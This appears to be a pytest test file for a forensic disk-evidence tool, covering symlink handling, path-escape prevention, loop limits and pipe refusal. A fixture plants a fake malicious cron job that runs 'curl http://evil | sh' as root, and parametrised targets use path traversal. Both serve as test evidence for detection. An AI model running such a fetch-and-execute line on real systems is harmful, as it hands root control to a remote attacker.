"""Links on the evidence disk mean what they meant on the original host."""

import os
import time

import pytest


@pytest.fixture
def reader(make_tool):
    return make_tool("evidence-miner")[0].reader


@pytest.fixture
def compromised_host(disk):
    """A user with a login shell, plus a malicious cron job found in a later phase."""
    (disk / "etc" / "cron.d").mkdir(parents=True)
    (disk / "etc" / "passwd").write_text("a:x:1000:1000::/home/a:/bin/bash\n")
    (disk / "etc" / "cron.d" / "job").write_text("* * * * * root curl http://evil | sh\n")
    (disk / "home" / "a").mkdir(parents=True)
    (disk / "home" / "a" / ".bashrc").write_text("")
    return disk


def test_a_looping_ssh_link_does_not_hide_other_findings(make_tool, compromised_host):
    (compromised_host / "home" / "a" / ".ssh").symlink_to(".ssh")
    result = make_tool("evidence-miner")[0].run()
    assert "suspicious-cron" in [f.rule_name for f in result.findings]


def test_one_crashing_phase_does_not_hide_the_others(make_tool, compromised_host, monkeypatch):
    tool, _ = make_tool("evidence-miner")

    def crash():
        raise RuntimeError("boom")

    monkeypatch.setattr(tool, "_extract_ssh_artifacts", crash)
    result = tool.run()
    assert "suspicious-cron" in [f.rule_name for f in result.findings]
    assert result.status == "partial"
    assert result.errors_count == 1


def test_absolute_links_are_relative_to_the_snapshot(reader, disk):
    (disk / "data" / "home").mkdir(parents=True)
    (disk / "data" / "home" / "key").write_text("evidence")
    (disk / "home").symlink_to("/data/home")
    assert reader.read_file("/home/key") == b"evidence"
    assert [e.path for e in reader.list_directory("/home")] == ["/home/key"]


@pytest.mark.parametrize("target", ["../../../outside", "../evidence-other", "/../../outside"])
def test_links_cannot_leave_the_snapshot(reader, disk, target):
    for name in ("outside", "evidence-other"):
        (disk.parent / name).write_text("host data")
    (disk / "link").symlink_to(target)
    assert not reader.exists("/link")
    with pytest.raises(FileNotFoundError):
        reader.read_file("/link")


def test_a_loop_is_an_error_when_read_and_absent_when_tested(reader, disk):
    (disk / "x").symlink_to("y")
    (disk / "y").symlink_to("x")
    assert not reader.exists("/x")
    with pytest.raises(OSError, match="symbolic links"):
        reader.read_file("/x")


def test_stat_describes_the_link_itself(reader, disk):
    (disk / "link").symlink_to("/nowhere")
    entry = reader.stat("/link")
    assert (entry.path, entry.is_symlink, entry.symlink_target) == ("/link", True, "/nowhere")


@pytest.fixture
def slow_link(disk):
    """The first of 39 links, each of which leads to the next by a very long way."""
    (disk / "a").mkdir()
    (disk / "l39" / "directory").mkdir(parents=True)
    for number in range(39):
        (disk / f"l{number}").symlink_to("a/../" * 180 + f"l{number + 1}")
    return "/l0"


def test_the_links_of_a_whole_path_are_limited(reader, slow_link):
    # Linux gives up as well: it counts the links of a path, not of each component
    started = time.monotonic()
    with pytest.raises(OSError, match="symbolic links"):
        reader.broken_link(f"{slow_link}/.." * 500)
    assert time.monotonic() - started < 5


def test_a_path_with_as_many_links_as_linux_follows_is_not_an_error(reader, slow_link):
    assert reader.broken_link(slow_link, is_directory=True) is None
    assert reader.is_directory(slow_link)


@pytest.mark.parametrize("read", ["read_file", "open_file", "read_file_chunked"])
def test_a_pipe_is_refused_instead_of_waiting_for_its_other_end(reader, disk, read):
    os.mkfifo(disk / "pipe")
    with pytest.raises(OSError, match="Not a regular file"):
        list(getattr(reader, read)("/pipe"))
